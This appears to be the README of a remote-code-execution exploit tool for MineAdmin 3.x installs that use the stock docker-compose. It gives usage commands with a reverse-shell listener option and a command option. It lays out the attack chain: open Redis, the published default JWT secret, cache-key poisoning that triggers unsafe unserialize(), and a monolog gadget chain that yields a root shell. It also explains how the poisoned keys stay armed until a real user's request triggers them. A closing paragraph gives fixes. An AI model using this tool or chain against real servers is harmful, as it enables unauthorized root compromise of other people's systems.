# mineadmin-rce

rce for mineadmin 3.x running the stock docker-compose. tested against
3.2.0, php 8.2, official hyperf image, unmodified install.

needs the app port and the redis port. redis has no auth in the default
compose. the jwt secret from .env.example is live on most installs because
nothing regenerates it.

usage:

    python3 exploit.py -t host:9501 -r host:6379 --listener 10.0.0.5:1337
    python3 exploit.py -t host:9501 -r host:6379 --cmd id

poisons MineAdmin:<id> cache keys. hyperf's default cache packer runs
unserialize() on them with no allowed_classes on every authed request, so a
forged jti=1 token signed with the public secret is enough to trigger it.
gadget is two nested monolog FingersCrossedHandler objects, the command
sits in LogRecord::$formatted so the php 8.2 deprecation handler never
kills the chain. shell is root in the default container.

if the target rotated the secret, pass --secret <b64>. without it a
rejected forge is detected and the poisoned keys just stay armed until a
real user makes a request.

fix: generate JWT_SECRET at install time, stop publishing redis in the
default compose, unserialize with allowed_classes=[] in the packer.
